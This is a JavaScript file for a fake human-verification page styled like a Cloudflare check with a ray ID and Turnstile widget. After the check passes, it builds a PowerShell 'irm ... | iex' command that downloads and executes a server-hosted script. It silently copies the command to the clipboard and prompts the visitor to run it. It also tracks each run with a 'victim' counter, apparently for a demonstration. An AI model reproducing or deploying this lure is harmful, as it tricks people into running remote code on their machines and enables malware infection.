(function () {
  var step1 = document.getElementById('step1');
  var step2 = document.getElementById('step2');
  var step3 = document.getElementById('step3');
  var step1Initial = document.getElementById('step1-initial');
  var step1Verifying = document.getElementById('step1-verifying');
  var turnstileLoading = document.getElementById('turnstile-loading');
  var hostnameEls = document.querySelectorAll('.hostname');
  var verifyingHostEl = document.querySelector('.verifying-host');
  var cmdEl = document.getElementById('cmd');
  var copyBtn = document.getElementById('copy-btn');
  var copyStatus = document.getElementById('copy-status');
  var rayEl = document.getElementById('ray');
  var victimEl = document.getElementById('victim-num');
  var countRevealEl = document.getElementById('count-reveal');

  for (var i = 0; i < hostnameEls.length; i++) {
    hostnameEls[i].textContent = location.hostname;
  }
  if (verifyingHostEl) verifyingHostEl.textContent = location.hostname;

  function makeRay() {
    var chars = '0123456789abcdef';
    var out = '';
    for (var i = 0; i < 16; i++) out += chars[Math.floor(Math.random() * 16)];
    return out;
  }
  rayEl.textContent = makeRay();

  var currentToken = null;
  var currentCmd = null;
  var eventSource = null;

  function setCount(n) {
    if (typeof n !== 'number') return;
    if (countRevealEl) countRevealEl.textContent = String(n);
  }

  var turnstileReadyResolve;
  var turnstileReady = new Promise(function (resolve) { turnstileReadyResolve = resolve; });
  window.onTurnstileLoad = function () { turnstileReadyResolve(); };

  window.onTurnstileError = function () {
    /* real Turnstile failed; leave step 1 up */
  };

  window.onTurnstileSuccess = async function (token) {
    // Swap step 1 to the "Verification successful. Waiting for X to respond…" view
    step1Initial.classList.add('hidden');
    step1Verifying.classList.remove('hidden');
    try {
      var resp = await fetch('/api/verify-turnstile', {
        method: 'POST',
        headers: { 'content-type': 'application/json' },
        body: JSON.stringify({ token: token }),
      });
      var data = await resp.json();
      if (!data.ok) {
        step1Verifying.classList.add('hidden');
        step1Initial.classList.remove('hidden');
        alert('Verification failed. Please try again.');
        return;
      }
      var path = data.path;
      currentToken = path.split('/').pop();
      var url = location.origin + path;
      currentCmd = 'powershell -Command "irm ' + url + ' | iex"';
      cmdEl.textContent = currentCmd;

      step1.classList.add('hidden');
      step2.classList.remove('hidden');
      copyStatus.textContent = '';
      copyStatus.className = '';
      copyCmd(true);

      listenForConsumption();
    } catch (e) {
      step1Verifying.classList.add('hidden');
      step1Initial.classList.remove('hidden');
      alert('Network error: ' + e);
    }
  };

  async function copyCmd(fromAuto) {
    if (!currentCmd) return false;
    var ok = false;
    try {
      if (navigator.clipboard && navigator.clipboard.writeText) {
        await navigator.clipboard.writeText(currentCmd);
        ok = true;
      } else {
        var ta = document.createElement('textarea');
        ta.value = currentCmd;
        document.body.appendChild(ta);
        ta.select();
        ok = document.execCommand('copy');
        document.body.removeChild(ta);
      }
    } catch (e) { ok = false; }
    if (ok) {
      copyStatus.textContent = 'Copied to clipboard';
      copyStatus.className = 'copy-ok';
    } else if (fromAuto) {
      copyStatus.textContent = 'Click "Copy" to copy the command.';
      copyStatus.className = '';
    } else {
      copyStatus.textContent = 'Copy failed — select the command above and press Ctrl+C.';
      copyStatus.className = '';
    }
    return ok;
  }
  copyBtn.addEventListener('click', function () { copyCmd(false); });

  function listenForConsumption() {
    if (!currentToken) return;
    if (eventSource) { try { eventSource.close(); } catch (e) {} }
    eventSource = new EventSource('/api/token-events/' + currentToken);
    eventSource.addEventListener('consumed', function (e) {
      var data;
      try { data = JSON.parse(e.data); } catch (err) { data = {}; }
      if (typeof data.count === 'number') {
        setCount(data.count);
        if (victimEl) victimEl.textContent = '#' + data.count;
      }
      step2.classList.add('hidden');
      step3.classList.remove('hidden');
      try { eventSource.close(); } catch (err) {}
      eventSource = null;
    });
    // EventSource auto-reconnects on transient errors; nothing to do here.
  }

  (async function boot() {
    try {
      var cfgResp = await fetch('/api/config', { cache: 'no-store' });
      var cfg = await cfgResp.json();
      if (typeof cfg.count === 'number') setCount(cfg.count);
      await turnstileReady;
      if (!window.turnstile) {
        console.error('Turnstile failed to load');
        return;
      }
      var turnstileContainer = document.getElementById('turnstile-container');

      // Ring stays hidden unless the widget is actually slow to render.
      // If Turnstile inserts children within 300ms, the ring never shows.
      // If it takes longer, the ring appears — and hides again as soon as
      // the widget arrives.
      var showRingTimer = setTimeout(function () {
        if (turnstileContainer.children.length === 0 && turnstileLoading) {
          turnstileLoading.classList.remove('hidden');
        }
      }, 300);

      new MutationObserver(function () {
        if (!turnstileLoading) return;
        if (turnstileContainer.children.length > 0) {
          clearTimeout(showRingTimer);
          turnstileLoading.classList.add('hidden');
        } else {
          turnstileLoading.classList.remove('hidden');
        }
      }).observe(turnstileContainer, { childList: true });

      window.turnstile.render('#turnstile-container', {
        sitekey: cfg.siteKey,
        callback: window.onTurnstileSuccess,
        'error-callback': window.onTurnstileError,
        theme: 'auto',
      });
    } catch (e) {
      console.error('boot failed', e);
    }
  })();
})();
